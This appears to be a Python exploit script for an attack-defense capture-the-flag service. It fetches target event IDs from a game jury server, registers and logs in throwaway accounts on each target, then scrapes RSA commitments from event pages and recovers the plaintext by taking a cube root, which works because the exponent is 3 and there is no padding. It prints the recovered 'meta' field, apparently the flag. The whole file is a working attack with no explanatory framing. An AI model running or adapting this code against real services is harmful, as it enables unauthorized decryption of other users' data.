import json
import secrets
import sys
from typing import Any, Optional
from urllib.parse import urlparse

import requests
from bs4 import BeautifulSoup
from gmpy2 import iroot

JURY_IP = "10.10.10.10"
IP = sys.argv[1]
BASE_APP = f"http://{IP}:10000"
ATTACK_DATA_KEY = "pickme-full-house"
REQUEST_TIMEOUT = 15
EXPECTED_EXPONENT = 3


def fetch_targets() -> list[dict[str, Any]]:
    response = requests.get(
        f"http://{JURY_IP}/api/client/attack_data",
        timeout=REQUEST_TIMEOUT,
    )
    response.raise_for_status()
    payload = response.json()
    raw_items = payload.get(ATTACK_DATA_KEY, {}).get(IP, [])
    targets: list[dict[str, Any]] = []
    for raw_item in raw_items:
        if isinstance(raw_item, str):
            item = json.loads(raw_item.replace("'", '"'))
        else:
            item = raw_item
        if item.get("event_id"):
            targets.append(item)
    return targets


def register_player(session: requests.Session, username: str, password: str) -> bool:
    try:
        response = session.post(
            f"{BASE_APP}/register",
            data={"user": username, "pwd": password, "pwd2": password},
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return False
    return (
        response.status_code == 302
        and "login" in response.headers.get("Location", "")
    )


def login_player(session: requests.Session, username: str, password: str) -> bool:
    try:
        response = session.post(
            f"{BASE_APP}/login",
            data={"user": username, "pwd": password},
            allow_redirects=False,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return False
    if response.status_code != 302:
        return False
    return urlparse(response.headers.get("Location", "")).path == "/"


def extract_commitment(session: requests.Session, event_id: str) -> Optional[tuple[int, int, int]]:
    try:
        response = session.get(
            f"{BASE_APP}/event/{event_id}",
            timeout=REQUEST_TIMEOUT,
        )
    except requests.RequestException:
        return None
    if response.status_code != 200:
        return None
    page = BeautifulSoup(response.text, "html.parser")
    values: dict[str, str] = {}
    for key, element_id in (
        ("c", "commit-c"),
        ("n", "commit-n"),
        ("e", "commit-e"),
    ):
        element = page.find(id=element_id)
        if element is None:
            return None
        values[key] = element.get_text(strip=True)
    try:
        return int(values["c"], 16), int(values["n"], 16), int(values["e"])
    except (KeyError, ValueError):
        return None


def extract_meta(session: requests.Session, event_id: str) -> Optional[str]:
    commitment = extract_commitment(session, event_id)
    if commitment is None:
        return None
    ciphertext, modulus, exponent = commitment
    if exponent != EXPECTED_EXPONENT:
        return None
    root_value, exact = iroot(ciphertext, exponent)
    if not exact:
        return None
    root = int(root_value)
    if pow(root, exponent, modulus) != ciphertext:
        return None
    raw_payload = root.to_bytes((root.bit_length() + 7) // 8, "big")
    try:
        data = json.loads(raw_payload.decode("utf-8"))
    except (UnicodeDecodeError, json.JSONDecodeError):
        return None
    meta = data.get("meta")
    return meta if isinstance(meta, str) else None


def main() -> None:
    try:
        targets = fetch_targets()
    except (requests.RequestException, ValueError, KeyError) as exc:
        print(f"не удалось получить attack_data: {exc}", file=sys.stderr)
        return

    for item in targets:
        event_id = str(item["event_id"])
        session = requests.Session()
        username = "rsa_" + secrets.token_hex(6)
        password = secrets.token_hex(12)
        if not register_player(session, username, password):
            print(f"{event_id}: не удалось зарегистрироваться", file=sys.stderr)
            continue
        if not login_player(session, username, password):
            print(f"{event_id}: не удалось войти", file=sys.stderr)
            continue
        meta = extract_meta(session, event_id)
        if meta is None:
            print(f"{event_id}: не удалось расшифровать метаданные", file=sys.stderr)
            continue
        print(meta)


if __name__ == "__main__":
    main()
